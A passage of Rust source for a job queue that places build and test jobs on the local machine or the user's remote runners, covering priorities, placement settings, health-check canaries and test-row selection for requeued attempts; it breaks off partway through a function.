//! One queue for every machine (docs/develop/hub.md, "Runners: the queue"; design §6.8, §7.4): this machine (the local
//! runner) and the user's runners, over the job store ([`super::job`]: every job's one truth, read at every look) and
//! driven through `forseti` at every tick (every 2 s and on every event).
//!
//! A tick orders the queued jobs (`effective_priorities`, `queue_order`, then fairness between projects with
//! `Drr::order`), places each (`forseti::pick` over this machine and the runners that may take it), and either starts
//! it here (the local runner's admission), offers it to a runner (a new attempt with a nonce: `runners::attempts`), or
//! tells the store why it waits (every machine with its refusal). A runner's frames come back through
//! [`Queue::on_link`]; its verdicts, losses and late results are the store's events, and go to the job layer as
//! [`Outcome`]s.

use super::artifacts::{self, ArtifactIndex};
use super::attempts::{self, Effect, Event as AEvent, Listed, Rows};
use super::health::{self, Facts, StrikeCtx, Strikes};
use super::job::{self as jb, Class, End, Held, How, Job as QJob, Phase, Refusal, Site, Why};
use super::keys::{self, Keys};
use super::link::{LinkEvent, Route, Session};
use super::local::LocalRunner;
use super::redact::{self, Redactor};
use super::returned;
use super::sync::{self, Frozen, SyncPlan};
use crate::exec::Starter;
use forseti::{
    Accept, Candidate, Drr, Expect, Expected, HistRow, Job, JobId, JobSpec, JobState, JobTrust,
    Kind, Lane, Learned, Os, Pick, PlaceCtx, Priority, ProjectId, Range, RunnerState, RunnerTrust,
    RunningJob, WaitReason, Warmth, Weight,
};
use serde::{Deserialize, Serialize};
use serde_json::{Value, json};
use sleipnir::linux::podman::Feature;
use sleipnir::proto::{Frame, JobRef, ManifestEntry, Nonce, PROTO_VERSION, Sha256};
use std::collections::{BTreeMap, BTreeSet, HashMap};
use std::path::PathBuf;
use std::sync::{Arc, Mutex, Weak};
use std::time::Duration;
use tokio::sync::mpsc;

/// How often the queue ticks when nothing happens.
pub const TICK: Duration = Duration::from_secs(2);
/// This machine's name in rows and placement.
pub const LOCAL: &str = "local";

/// The `kv` key prefix of this machine's opt-in features of a project (`local-feature/<project>`).
pub const LOCAL_FEATURE_KV: &str = "local-feature/";
/// How much sooner a cloud machine must finish than the best own one (`runners-cloud-after`, phase 2).
const CLOUD_AFTER_S: f64 = 120.0;
/// How long `connect` waits for a new link's `hello-ok` before it returns with the link still `unreachable` (the link
/// goes on either way): the org hub's link took 3 s for one ssh call, and `serve` starts after it; a busy runner (load
/// 33 on 24 cores, 2026-11-28) answered past 5 s, so the wait is the link's own timeout's scale.
pub const HELLO_SETTLE: Duration = Duration::from_secs(30);

/// What started a job, besides who: a request (the user's or an agent's), the splitter (F2), a plan's or gate's bulk,
/// or the hub's own upkeep (image builds, cache warm-ups).
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Origin {
    Request,
    Splitter,
    Bulk,
    Upkeep,
}

/// A job's priority from who started it and how (design §6.8.1): 1 for the user's request, 2 for the splitter's
/// probes and reruns, 3 for an agent's `job_start`, 4 for a plan's or gate's bulk, 5 for `background` work and the
/// hub's upkeep. `background` only lowers.
pub fn priority_of(starter: &Starter, background: bool, from: Origin) -> Priority {
    if background {
        return Priority::P5;
    }
    match from {
        Origin::Splitter => Priority::P2,
        Origin::Bulk => Priority::P4,
        Origin::Upkeep => Priority::P5,
        Origin::Request => match starter {
            Starter::User => Priority::P1,
            Starter::Session(_) | Starter::Sealed(_) => Priority::P3,
        },
    }
}

/// Where a job may run: anywhere allowed (`auto`), this machine, or one runner.
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum Machine {
    #[default]
    Auto,
    Local,
    Runner(String),
}

impl Machine {
    /// `exec/start`'s `machine`: none or `auto`, `local`, or a runner's name.
    pub fn parse(s: Option<&str>) -> Machine {
        match s {
            None | Some("auto") => Machine::Auto,
            Some("local") => Machine::Local,
            Some(n) => Machine::Runner(n.into()),
        }
    }
}

/// A project's send mode (`runners.send`): which of its jobs may leave this machine.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum SendMode {
    All,
    #[default]
    Heavy,
    None,
}

impl SendMode {
    pub fn parse(s: &str) -> Option<SendMode> {
        match s {
            "all" => Some(SendMode::All),
            "heavy" => Some(SendMode::Heavy),
            "none" => Some(SendMode::None),
            _ => None,
        }
    }

    fn forseti(self) -> forseti::place::Send {
        match self {
            SendMode::All => forseti::place::Send::All,
            SendMode::Heavy => forseti::place::Send::Heavy,
            SendMode::None => forseti::place::Send::None,
        }
    }
}

/// Where and how a job is placed, as its start asked and its project's settings say.
#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
#[serde(default)]
pub struct Placement {
    pub machine: Machine,
    /// The machine is the user's choice (their start, a move, or the session's preference they set): its job's row
    /// says "pinned by you".
    pub by_user: bool,
    pub heavy: bool,
    /// The keys it needs, by name.
    pub keys: Vec<String>,
    pub local_only: bool,
    pub background: bool,
    pub writes: Vec<String>,
    /// The priority the user asked for (the user's connections only).
    pub priority: Option<u8>,
    pub send: SendMode,
    /// The starter's `machines` matrix cell allows sending it away.
    pub machines_cell: bool,
    /// The image a runner runs a command job in (`runners.image`), or a container job's own.
    pub image: Option<String>,
    /// The project's weight in fairness (`runners.weight`).
    pub weight: f64,
    /// The project's visibility (`runners.project-visibility`): with the commit on the origin, what makes a job
    /// public.
    pub visibility: sync::Visibility,
    /// The project lets a shared runner have its overlay, once scanned (`runners.shared-overlay`).
    pub shared_overlay: bool,
    /// The name of the project's read-only deploy key or token (`runners.origin-key`): a `mine` or `my-cloud`
    /// runner fetches a private origin with it. A key like any other: held in memory, sent in a `key` frame.
    pub origin_key: Option<String>,
    /// A test job's rows, when its suite supports row selection: a requeue then runs only the rows without a result.
    pub suite: Option<Suite>,
    /// The hosts (`host:port`) the job's network grant reaches: a container job's matrix cell over
    /// `agents.net-hosts`, as its proxy here would allow them. A runner's job proxy gets the same list; none: the
    /// job has no network.
    pub net_hosts: Vec<String>,
    /// The OS it needs (`exec/start`'s `os`): a `macos` job places only on a Mac runner.
    pub os: Os,
    /// The features it needs: for a Mac job, `xcode-clt` and a `brew:NAME` for each of its project's
    /// `runners.mac-tools`.
    pub features: Vec<String>,
    /// The jobs it needs (`exec/start`'s `needs`): it starts once each passed, and ends as infra if one did not.
    pub needs: Vec<String>,
    /// The lane (`exec/start`'s `lane` and `whole_machine`): work, or a timing run on the island or the whole machine.
    pub lane: forseti::Lane,
    /// Why its tree is in no registered project (the hub's project registry, [`super::projects`]), with what to do;
    /// none: it is in one, `JobSpec.project`. A runner never takes such a job: it runs here, or waits as
    /// [`WaitReason::NotRegistered`].
    pub unregistered: Option<String>,
    /// The job reads the pack overlay's files (`jobs-overlay`): they stay on the user's own runners, so only a `mine`
    /// runner takes it (`its overlay stays on your own runners`).
    pub pack_overlay: bool,
    /// What the job's pack entry declares (a check's stage, [`super::check::PackJob`]): the hub puts it in the job's
    /// scheduler spec. None: the job is a command.
    pub pack: Option<super::check::PackJob>,
}

/// The argv item that stands for the selector of the rows an attempt runs: the whole item is replaced by the dialect's
/// items (`forseti::dialect`), never text inside an item, so a row name is never read by a shell.
pub const ROWS: &str = "{rows}";

/// A test job whose suite supports row selection: the row parser that reads its log (`forseti`'s registry names:
/// `libtest`, `junit`, `tap`, …), the selector dialect that renders a selection (none: it cannot select rows), and its
/// rows in listing order. Its command holds [`ROWS`] as one item where the selector goes.
#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
pub struct Suite {
    pub parser: String,
    #[serde(default)]
    pub dialect: Option<String>,
    pub listed: Vec<String>,
    /// The group (`classname`) a listed row's parser reported, by row name: what a template's `{class}` renders. A row
    /// with none has an empty class. Only rows read by the `junit` parser have one.
    #[serde(default, skip_serializing_if = "std::collections::BTreeMap::is_empty")]
    pub classes: std::collections::BTreeMap<String, String>,
}

impl Suite {
    /// COMMAND with [`ROWS`] replaced by the selector of ROWS' names (every listed row on a first attempt).
    pub fn expand(
        &self,
        command: &[String],
        rows: &[String],
    ) -> villa::Result<(Vec<String>, String)> {
        let Some(name) = self.dialect.as_deref() else {
            return Err(villa::Error::invalid("the suite names no selector dialect"));
        };
        let items = forseti::dialect::by_name_for(name, &self.classes)?.selector(rows)?;
        let mut out = Vec::with_capacity(command.len() + items.len());
        for a in command {
            if a == ROWS {
                out.extend(items.iter().cloned());
            } else {
                out.push(a.clone());
            }
        }
        Ok((out, items.join(" ")))
    }
}

impl Default for Placement {
    fn default() -> Placement {
        Placement {
            machine: Machine::Auto,
            by_user: false,
            heavy: false,
            keys: vec![],
            local_only: false,
            background: false,
            writes: vec![],
            priority: None,
            send: SendMode::Heavy,
            machines_cell: true,
            image: None,
            weight: 1.0,
            visibility: sync::Visibility::Private,
            shared_overlay: false,
            origin_key: None,
            suite: None,
            net_hosts: vec![],
            os: Os::Linux,
            features: vec![],
            needs: vec![],
            lane: forseti::Lane::Work,
            unregistered: None,
            pack_overlay: false,
            pack: None,
        }
    }
}

impl Placement {
    /// Whether a job placed so could leave this machine at all, so its inputs are frozen for a runner.
    pub fn may_leave(&self) -> bool {
        self.machine != Machine::Local && !self.local_only && self.send != SendMode::None
    }
}

/// A forseti job spec with nothing declared but its name: the shape a hub job starts from.
pub fn blank_spec(name: &str) -> JobSpec {
    JobSpec {
        os: Os::Linux,
        name: name.into(),
        kind: Kind::Other,
        weight: Weight::Light,
        suite: None,
        tree: PathBuf::new(),
        cwd: PathBuf::new(),
        command: vec![],
        select: None,
        needs: vec![],
        inputs_extra: vec![],
        inputs_outside: vec![],
        features: vec![],
        cores: Range { min: 1, max: 1 },
        mem_mib: Range {
            min: 512,
            max: 4096,
        },
        disk_gib: 0,
        timeout_s: 3600,
        restartable: true,
        writes_tree: false,
        priority: None,
        for_user: None,
        gate: None,
        expect: Expect::default(),
        outputs: vec![],
        state: vec![],
        on: None,
        lane: Lane::Work,
        fresh: false,
        stop_on_red: false,
        project: forseti::ProjectId::default(),
        role: Default::default(),
        trust: JobTrust::Private,
        keys: vec![],
        local_only: false,
        writes: vec![],
        derived: Default::default(),
        artifacts: vec![],
    }
}

/// A job entering the queue.
#[derive(Clone, Debug)]
pub struct Submit {
    pub id: String,
    /// The session that started it; none: the user.
    pub session: Option<String>,
    pub own: Priority,
    pub spec: JobSpec,
    pub place: Placement,
    /// What the job layer starts it from (its `Pending`), kept with it.
    pub pending: Value,
    /// Its inputs, frozen at submit: what a runner syncs. None: it can only run here, in its worktree as it is.
    pub inputs: Option<Frozen>,
}

/// A runner the queue may place on, as its registry record says (Task 19 fills these in).
#[derive(Clone, Debug)]
pub struct RemoteRunner {
    pub name: String,
    pub trust: RunnerTrust,
    pub accept: Accept,
    /// The OS its jobs run on (placement matches a job's `os` before its features).
    pub os: Os,
    /// Its architecture (`x86_64`, `aarch64`): part of a unit's pass-record key, so a pass on one never counts for the
    /// other.
    pub arch: String,
    /// An attempt's grace there (`RunnerCfg::grace`).
    pub grace_s: u64,
    /// The image its health check's canary runs `true` in, by digest.
    pub image: Option<String>,
}

/// A runner as the queue sees it: `ready`, `benched: REASON (HH:MM, HH:MM)`, …; its strikes and the last one's reason.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct RunnerRow {
    pub state: String,
    pub strikes: u32,
    pub last: Option<String>,
    /// When its last health check passed (wall seconds; none since the hub started).
    pub checked: Option<u64>,
}

/// What the queue tells the job layer.
#[derive(Clone, Debug, PartialEq)]
pub enum Outcome {
    /// A runner's verdict for the job's current attempt (its `result.json`). SHARED: the runner's name when it is a
    /// `shared` one (its result is labelled and never counts for a gate).
    Done {
        id: String,
        attempt: u32,
        result: Value,
        shared: Option<String>,
        /// The runner it ran on, kept in the job's row once the queue has forgotten it.
        machine: Option<String>,
        /// What it returned to put back (a job that declared `writes` or `outputs`, on a runner).
        back: Option<returned::Back>,
    },
    /// The job's runner is gone and the job isn't restartable.
    Lost { id: String },
    /// A late attempt's result, kept as that attempt's, never applied.
    Late {
        id: String,
        attempt: u32,
        result: Value,
    },
}

/// What a tick did: the jobs to start here now, and what ended.
#[derive(Debug, Default)]
pub struct Ticked {
    pub starts: Vec<String>,
    pub outcomes: Vec<Outcome>,
    /// Jobs here evicted for a whole-machine run's drain, or by this machine's ladder in danger: the job layer stops
    /// each and starts it again.
    pub evict: Vec<String>,
}

/// A job's row as the queue knows it.
#[derive(Clone, Debug, PartialEq)]
pub struct Row {
    pub machine: Option<String>,
    pub attempt: Option<u32>,
    pub waiting: Option<String>,
    pub priority: u8,
    /// Why it was placed where it runs and not elsewhere ([`why_placed`]); none while it waits.
    pub placed_why: Option<String>,
}

/// What [`Queue::move_job`] did.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Moved {
    /// It waited: it now waits for the machine named, and the queue ticks again.
    Requeued,
    /// It is already there (running, or pinned there): nothing changed.
    Same,
    /// It runs on this machine: nothing stopped (only the user's Restart on the hub's card moves it,
    /// [`Queue::restart_on`]).
    Running(String),
}

/// Submit S at NOW as the job store's job (its phase set by the store's `enter`).
fn new_job(s: &Submit, now: u64) -> QJob {
    let shared_why = s.inputs.as_ref().and_then(|f| {
        sync::overlay_for(f, RunnerTrust::Shared)
            .err()
            .map(|e| e.message().to_owned())
    });
    let kind = if s.spec.derived.build.is_some() {
        jb::Kind::Build
    } else if s.place.pack.is_some() {
        jb::Kind::Stage
    } else {
        jb::Kind::Command
    };
    QJob {
        id: s.id.clone(),
        kind,
        session: s.session.clone(),
        own: s.own,
        submitted: now,
        spec: s.spec.clone(),
        place: s.place.clone(),
        pending: s.pending.clone(),
        input: s.inputs.as_ref().map(|f| f.input_key.clone()),
        builds: s.spec.derived.build.as_ref().map(|b| b.key.0.clone()),
        shared_why,
        placed_why: None,
        attempt: 0,
        phase: Phase::Held(Held::Needs(vec![])),
    }
}

/// The requeue a reason of the attempt protocol's ([`attempts::RUNNER_LOST`], …) is.
fn requeue_of(reason: &str) -> jb::Requeue {
    match reason {
        attempts::PREEMPTED => jb::Requeue::Preempted,
        attempts::REFUSED => jb::Requeue::Refused,
        attempts::MOVED => jb::Requeue::Moved,
        attempts::EVICTED => jb::Requeue::Evicted,
        _ => jb::Requeue::RunnerLost,
    }
}

/// How a machine's refusal R of a job ends: by itself, when the user acts (the command that does it), or never.
/// RUNNER is the machine, STATE its state (a login's command is in it).
fn class_of(r: &WaitReason, runner: &str, state: Option<&RunnerState>) -> Class {
    match r {
        WaitReason::Benched => Class::NeedsUser(format!("ratatoskr runner unbench {runner}")),
        WaitReason::NeedsLogin => match state {
            Some(RunnerState::NeedsLogin(cmd)) => Class::NeedsUser(cmd.clone()),
            _ => Class::NeedsUser(format!("log in to {runner} as its card says")),
        },
        WaitReason::NeedsKeys => Class::NeedsUser(format!("give {runner} its keys on its card")),
        WaitReason::AwaitingConfirm => Class::NeedsUser(format!("confirm {runner} on its card")),
        WaitReason::Features(_) => Class::NeedsUser(format!("drgnx runner check {runner}")),
        WaitReason::Trust(_)
        | WaitReason::Os(_)
        | WaitReason::Pinned
        | WaitReason::Mode
        | WaitReason::Matrix
        | WaitReason::NotRegistered(_)
        | WaitReason::NotAllowed(_)
        | WaitReason::NoRunner
        | WaitReason::NoIsland
        | WaitReason::DiskNetwork => Class::Never,
        _ => Class::Transient,
    }
}

/// One machine's refusal.
fn refusal(machine: &str, reason: WaitReason, class: Class, last_seen: Option<u64>) -> Refusal {
    Refusal {
        machine: machine.into(),
        reason,
        class,
        last_seen,
    }
}

/// How many `sync-need` answers one attempt's sync may take before the hub gives it up.
const SYNC_ROUNDS: u32 = 6;

/// One attempt's sync under way (design §6.2): the answers so far, and the bundle the hub is sending it.
#[derive(Default)]
struct SyncSt {
    rounds: u32,
    bundle: Option<sync::BundleFile>,
    /// When the bundle went (the queue's clock): its answer times the link.
    sent_at: u64,
}

struct Remote {
    r: RemoteRunner,
    session: Session,
    state: RunnerState,
    strikes: Strikes,
    /// When the next health check is due (0: not yet set).
    next_check: u64,
    check: Option<Check>,
    /// The runner's clock against the hub's, from its last `pong`.
    skew: Option<health::Skew>,
    /// What its last `hello` said of linger: without it the runner's jobs end with its login, so an attempt there gets
    /// no grace.
    linger: bool,
    /// Its last `ready`: what it can take now (less what the hub offered it since), and the slots and images it holds.
    ready: Option<ReadyNow>,
    /// The input keys its attempts synced, newest last (at most [`SYNCED_KEPT`]): their bytes are there.
    synced: Vec<String>,
    /// The features its last probe offered (`probe-result`): what it has as a candidate (none before its first probe).
    features: Vec<String>,
    /// The opt-in container features the user allowed there, as (project, feature) (`runners/feature`).
    enabled: BTreeSet<(Feature, ProjectId)>,
    /// When its last health check passed.
    checked: Option<u64>,
}

impl Remote {
    /// An attempt's grace there: the registry's ([`RemoteRunner::grace_s`]) while its `hello` says it lingers, else 0.
    fn grace(&self) -> u64 {
        if self.linger { self.r.grace_s } else { 0 }
    }
}

/// How many synced input keys the queue remembers per runner.
const SYNCED_KEPT: usize = 64;

/// A runner's last `ready`.
struct ReadyNow {
    budget: forseti::Budget,
    /// The memory the runner had available, MiB.
    available_mib: u64,
    slots: Vec<String>,
    images: Vec<String>,
    on_battery: bool,
}

/// A job offered to, or running on, a runner, as backfill counts it: since when (its offer, then its start), how long
/// it is expected to take there, and what it holds (its grant once admitted, its minimum until then).
#[derive(Clone, Debug)]
struct OnMachine {
    machine: String,
    since: u64,
    expected_s: f64,
    reserve_mib: u64,
    cores: u32,
    priority: Priority,
    restartable: bool,
    /// Its start was warm (its slot and image there): its history row says so.
    warm: bool,
}

/// A health check under way: its canary's attempt, and what it found.
struct Check {
    started: u64,
    /// The canary's job id, once offered; none until then, and again after a refusal.
    canary: Option<String>,
    last_offer: u64,
    facts: Facts,
}

/// A health check's canary job id on RUNNER: letters and digits, as a runner takes a job id, and never a job of the
/// job layer's (theirs start with `x`).
fn canary_id(runner: &str, now: u64) -> String {
    let name: String = runner.chars().filter(char::is_ascii_alphanumeric).collect();
    format!("health{name}{now}")
}

fn is_canary(job: &str) -> bool {
    job.starts_with("health")
}

/// A write to `runtime.db`, in order.
type DbOp = Box<dyn FnOnce(&urdr::Connection) -> Result<(), urdr::Error> + Send>;

enum Db {
    Op(DbOp),
    Flush(tokio::sync::oneshot::Sender<()>),
}

/// How often this machine's disk guard passes, seconds (a runner's serve does it as often).
const LOCAL_DISK_EVERY_S: u64 = 600;

/// How long an ended job stays in the job store (`jobs.ended-days`, until its setting comes): a week.
const ENDED_KEPT_S: u64 = 7 * 24 * 3600;

struct St {
    /// Every job's one truth ([`super::job::Store`]): the queue keeps no job of its own, and reads it at every look.
    store: jb::Store,
    /// The ends the store gave outside a tick (a release, a stop), for the job layer at the next tick.
    outbox: Vec<Outcome>,
    /// When the store last dropped its old ended jobs ([`ENDED_KEPT_S`]).
    store_pruned: u64,
    local_running: BTreeMap<String, RunningJob>,
    last_local_start: forseti::LastStart,
    /// The jobs here whose slice couldn't be read, said once each; and how many times that was said.
    unread: BTreeSet<String>,
    unread_said: u32,
    drr: Drr,
    attempts: attempts::Core,
    runners: BTreeMap<String, Remote>,
    syncs: BTreeMap<(String, u32), SyncSt>,
    /// The started attempts of keyed jobs: the keys sent to each so far.
    keyed: BTreeMap<(String, u32), Vec<String>>,
    /// Each job's rows so far, by attempt (`rq_rows`).
    rows: BTreeMap<String, Rows>,
    /// Requeued attempts whose rows the next attempt reruns: cancelled when their runner lists them again, so a row
    /// never runs to its end twice.
    cancel_late: BTreeSet<(String, u32)>,
    /// The last runs of each history key on each machine (`rq_history`), and what placement learned from all of them.
    history: BTreeMap<String, BTreeMap<String, Vec<HistRow>>>,
    learned: Learned,
    /// The jobs on runners, as backfill counts them.
    on: BTreeMap<String, OnMachine>,
    /// This tick's head reservation (`forseti::backfill`): the head of the highest waiting priority that fits no
    /// machine now, and where and when it is to start.
    reservation: Option<forseti::backfill::Reservation>,
    /// The runner last told it holds the head (its `head` frame), with the head's start and memory need.
    head_told: Option<(String, u64, u64)>,
    /// The machine each session's next jobs go to, as the user moved the session (`machines/move`); kept in
    /// `asession.machine` and restored with the rest ([`Kept`]).
    prefs: BTreeMap<String, Machine>,
    /// Every machine's disk as its runner reports it, the pins sent and the orders (editing-model design §4.8).
    disk: super::disk::DiskRegister,
    /// What each project allows its jobs to pull or run ([`super::allow`]).
    allow: super::allow::Allow,
    /// This machine builds image artifacts: podman is on its PATH ([`Queue::set_local_podman`]).
    local_podman: bool,
    /// This machine's opt-in features per project (`drgnx runner feature local FEATURE on --project P`), kept in
    /// `runtime.db`'s `kv` as `local-feature/<project>` ([`Queue::set_local_feature`]).
    local_enabled: BTreeSet<(Feature, ProjectId)>,
    /// The artifact jobs a consumer's `enter` made but has not yet put in the queue: their `Building` row is no stale one.
    entering: BTreeSet<String>,
    /// Who watches which runner's resource stream and who waits for its history (Task 38).
    telemetry: super::telemetry::Relay,
    /// When this machine's next disk pass is due (seconds since the epoch; every ten minutes).
    local_disk_next: u64,
    /// This tick's drains (design §5.6): each machine a whole-machine timing run has, while it waits to start there
    /// or runs; no other job starts on it. The highest P1–P2 priority pending, while that holds every drain back.
    drains: BTreeMap<String, String>,
    drain_behind: Option<Priority>,
    /// When each machine's drain began (`forseti::drain_abandon`'s and `drain_may_evict_p5`'s start); until when a
    /// drain that gave up stays off; this tick's whole-machine runs whose drain gave up; and the jobs a drain evicted
    /// (once each).
    drain_since: BTreeMap<String, u64>,
    drain_off: BTreeMap<String, u64>,
    drain_gave_up: BTreeSet<String>,
    drain_evicted: BTreeSet<String>,
    /// The artifacts that exist or are being built (`artifacts`, migration 14).
    artifacts: ArtifactIndex,
    /// The per-unit pass records (`pass_records`, migration 17).
    records: super::records::Records,
    /// When the pass records are next pruned (seconds since the epoch; daily).
    records_next: u64,
    /// The units each unit-keyed job listed and what it will record, until it ends ([`super::unitcache`]).
    unit_runs: BTreeMap<String, super::unitcache::Run>,
    /// The unit list of each (project, role, stage)'s last run: its tree's key and the `NAME DIR DEP…` lines.
    unit_lists: BTreeMap<(String, String, String), (String, String)>,
    /// The checks under way, the jobs in flight by identity and the author's recent passes ([`super::checks`]).
    checks: super::checks::Checks,
    /// What each waiting job waits for, when that changed and what was said ([`super::waits`]).
    waitlog: super::waits::WaitLog,
    /// The resource graph at the last look, its events, and when they were last pruned ([`super::graph`]).
    graph: super::graph::Graph,
    graph_events: Vec<super::graph::Event>,
    graph_pruned: u64,
    /// The disk items each machine holds as last read, and when.
    graph_stored: Vec<(String, String)>,
    graph_disk_at: u64,
    /// Checks that ended and are not yet told ([`Queue::take_check_ends`]).
    check_ends: Vec<runstav::methods::runners::CheckEnded>,
    /// The last finished checks, so `jobs/check-state` answers after the end.
    finished_checks: BTreeMap<String, runstav::methods::runners::CheckEnded>,
    /// The progress guard's stops not yet said ([`Queue::guard_stop`]).
    stops: Vec<super::checks::Notice>,
    /// The guard's line of each local job under it (job id to line), as of its last reading.
    guards: BTreeMap<String, String>,
}

impl St {
    /// The queue's state over STORE, nothing else known yet.
    fn new(store: jb::Store) -> St {
        St {
            store,
            outbox: vec![],
            store_pruned: 0,
            local_running: Default::default(),
            last_local_start: Default::default(),
            unread: Default::default(),
            unread_said: 0,
            drr: Default::default(),
            attempts: Default::default(),
            runners: Default::default(),
            syncs: Default::default(),
            keyed: Default::default(),
            rows: Default::default(),
            cancel_late: Default::default(),
            history: Default::default(),
            learned: Default::default(),
            on: Default::default(),
            reservation: None,
            head_told: None,
            prefs: Default::default(),
            disk: Default::default(),
            allow: Default::default(),
            local_podman: false,
            local_enabled: Default::default(),
            entering: Default::default(),
            telemetry: Default::default(),
            local_disk_next: 0,
            drains: Default::default(),
            drain_behind: None,
            drain_since: Default::default(),
            drain_off: Default::default(),
            drain_gave_up: Default::default(),
            drain_evicted: Default::default(),
            artifacts: Default::default(),
            records: Default::default(),
            records_next: 0,
            unit_runs: Default::default(),
            unit_lists: Default::default(),
            checks: Default::default(),
            waitlog: Default::default(),
            graph: Default::default(),
            graph_events: vec![],
            graph_pruned: 0,
            graph_stored: vec![],
            graph_disk_at: 0,
            check_ends: vec![],
            finished_checks: Default::default(),
            stops: vec![],
            guards: Default::default(),
        }
    }

    /// Learns from ROW, then keeps it among the last [`forseti::history::MEMORY_RUNS`] of its key on its machine.
    fn learn(&mut self, row: HistRow) {
        let all = self.history_of(&row.key);
        self.learned.observe_run(&row, &all);
        let runs = self
            .history
            .entry(row.key.clone())
            .or_default()
            .entry(row.machine.clone())
            .or_default();
        runs.push(row);
        if runs.len() > forseti::history::MEMORY_RUNS {
            runs.remove(0);
        }
    }

    /// The runs of KEY on every machine.
    fn history_of(&self, key: &str) -> Vec<HistRow> {
        self.history
            .get(key)
            .map(|m| m.values().flatten().cloned().collect())
            .unwrap_or_default()
    }

    /// Job ID, while it is live (not ended).
    fn job(&self, id: &str) -> Option<QJob> {
        self.store.get(id).filter(|j| j.phase.ended().is_none())
    }

    /// How many jobs are on runner NAME (offered, running, detached or stopping there).
    fn on_runner(&self, name: &str) -> usize {
        self.store
            .live()
            .iter()
            .filter(|j| j.phase.runner() == Some(name))
            .count()
    }

    /// The store's rule's context at NOW.
    fn ctx(now: u64) -> jb::Ctx {
        jb::Ctx {
            now,
            wait_limit_s: jb::WAIT_LIMIT_S,
            stop_wait_s: jb::STOP_WAIT_S,
        }
    }

    /// EV happens to job ID at NOW (the store's one writer): what it causes. An event the job's phase can't take (a
    /// frame that came after its end, a requeue of a job the user stopped) changes nothing.
    fn apply(&mut self, id: &str, ev: jb::Event, now: u64) -> Vec<(String, jb::Effect)> {
        match self.store.apply(id, ev, &Self::ctx(now)) {
            Ok(fx) => fx,
            Err(e) => {
                tracing::debug!("runners: job {id}: {}", e.message());
                vec![]
            }
        }
    }

    /// Job ID ended with VERDICT (the store's [`jb::Effect::Ended`]): what its end means for its artifact and checks.
    fn on_end(&mut self, id: &str, verdict: &forseti::Verdict) {
        // an artifact job that passed is present where it ran; any other end clears its build
        self.artifacts.job_ended(
            &JobId(id.to_string()),
            matches!(
                verdict,
                forseti::Verdict::Pass | forseti::Verdict::Cached(_)
            ),
            0,
            crate::clock::wall_secs() as u64,
        );
        self.note_check_end(id, verdict);
    }

    /// What job ID's end means for the checks: an author's pass is kept for reuse (a red or an infra end is kept as a
    /// red, so it is never answered), and every check whose last stage this was is ready to be told.
    fn note_check_end(&mut self, id: &str, verdict: &forseti::Verdict) {
        let now = crate::clock::wall_secs() as u64;
        let (machine, started) = self
            .store
            .get(id)
            .map(|j| {
                (
                    j.phase
                        .site()
                        .map(|s| s.name().to_string())
                        .unwrap_or_default(),
                    j.submitted,
                )
            })
            .unwrap_or_default();
        let rows = self.rows.get(id).map(Rows::union).unwrap_or_default();
        let ran = rows.len() as u32;
        let failed = rows
            .values()
            .filter(|r| !matches!(r.verdict.as_str(), "pass" | "skip" | "skipped"))
            .count() as u32;
        let tests = (ran > 0).then_some((ran, failed));
        if let Some((identity, forseti::Role::Author)) = self.checks.identity_of(id) {
            let pass = matches!(
                verdict,
                forseti::Verdict::Pass | forseti::Verdict::Cached(_)
            );
            self.checks.record(
                &identity,
                id,
                forseti::cachekey::Counts {
                    ran,
                    skipped: 0,
                    failed,
                    crashed: 0,
                    counts_rows: ran > 0,
                },
                !pass,
                now,
            );
        }
        let ends = self.checks.ended(
            id,
            super::checks::JobEnd {
                verdict: verdict.clone(),
                tests,
                machine,
                started,
                ended: now,
                log: None,
            },
        );
        self.check_ends.extend(ends);
    }

    /// The machine-local paths SPEC holds exclusively: its `state`, and the folders of its `locked` caches
    /// ([`forseti::caches::locked_state`], from `derived.caches`).
    fn held_paths(spec: &JobSpec) -> Vec<PathBuf> {
        let mut paths = spec.state.clone();
        paths.extend(forseti::caches::locked_state(
            &spec.project.0,
            spec.role,
            &spec.derived.caches,
        ));
        paths
    }

    /// The path of SPEC that a job past the queue holds, and that job: the second job naming a path waits for the first
    /// and holds nothing (`WaitReason::State`).
    fn state_holder(&self, id: &str, spec: &JobSpec) -> Option<(PathBuf, JobId)> {
        let mine = Self::held_paths(spec);
        if mine.is_empty() {
            return None;
        }
        self.store
            .live()
            .into_iter()
            .filter(|j| !j.phase.queued() && j.id != id)
            .find_map(|j| {
                let theirs = Self::held_paths(&j.spec);
                mine.iter()
                    .find(|p| theirs.contains(p))
                    .map(|p| (p.clone(), JobId(j.id.clone())))
            })
    }

    /// What SPEC's history expects on MACHINE: its runs there, else its runs elsewhere (`forseti::expected`); unknown
    /// without any. Admission sizes the grant and the start gap from it.
    fn expected_on(&self, spec: &JobSpec, machine: &str) -> Expected {
        let (here, other): (Vec<HistRow>, Vec<HistRow>) = self
            .history_of(&forseti::history_key(spec))
            .into_iter()
            .partition(|r| r.machine == machine);
        forseti::expected(&here, &other, 1.0, None)
    }

    /// The time box SPEC is offered with on MACHINE: its own, capped at three times its p95 wall time there (else
    /// elsewhere's), design §5.7.
    fn timeout_on(&self, spec: &JobSpec, machine: &str) -> u64 {
        let (here, other): (Vec<HistRow>, Vec<HistRow>) = self
            .history_of(&forseti::history_key(spec))
            .into_iter()
            .partition(|r| r.machine == machine);
        let p95 = forseti::history::wall_p95_s(&here, &other, 1.0);
        sleipnir::linux::progress::wall_limit(spec.timeout_s, p95)
    }
}

/// The spec an attempt of a job runs. With a suite that supports row selection ([`selects_rows`]), its command's
/// [`ROWS`] becomes the selector of the listed rows that have no result in ROWS (all of them on a first attempt), and
/// `select` is that selector. Otherwise the spec as it is: a requeue reruns the whole job.
pub fn attempt_spec(spec: &JobSpec, suite: Option<&Suite>, rows: Option<&Rows>) -> JobSpec {
    let mut out = spec.clone();
    let Some(suite) = suite.filter(|s| selects_rows(spec, Some(s))) else {
        return out;
    };
    let done = rows.map(Rows::done).unwrap_or_default();
    let remaining = forseti::split::remaining_rows(&suite.listed, &done);
    // a name no dialect can render was refused at submit; if one gets here the job runs as it is
    let Ok((command, select)) = suite.expand(&spec.command, &remaining) else {
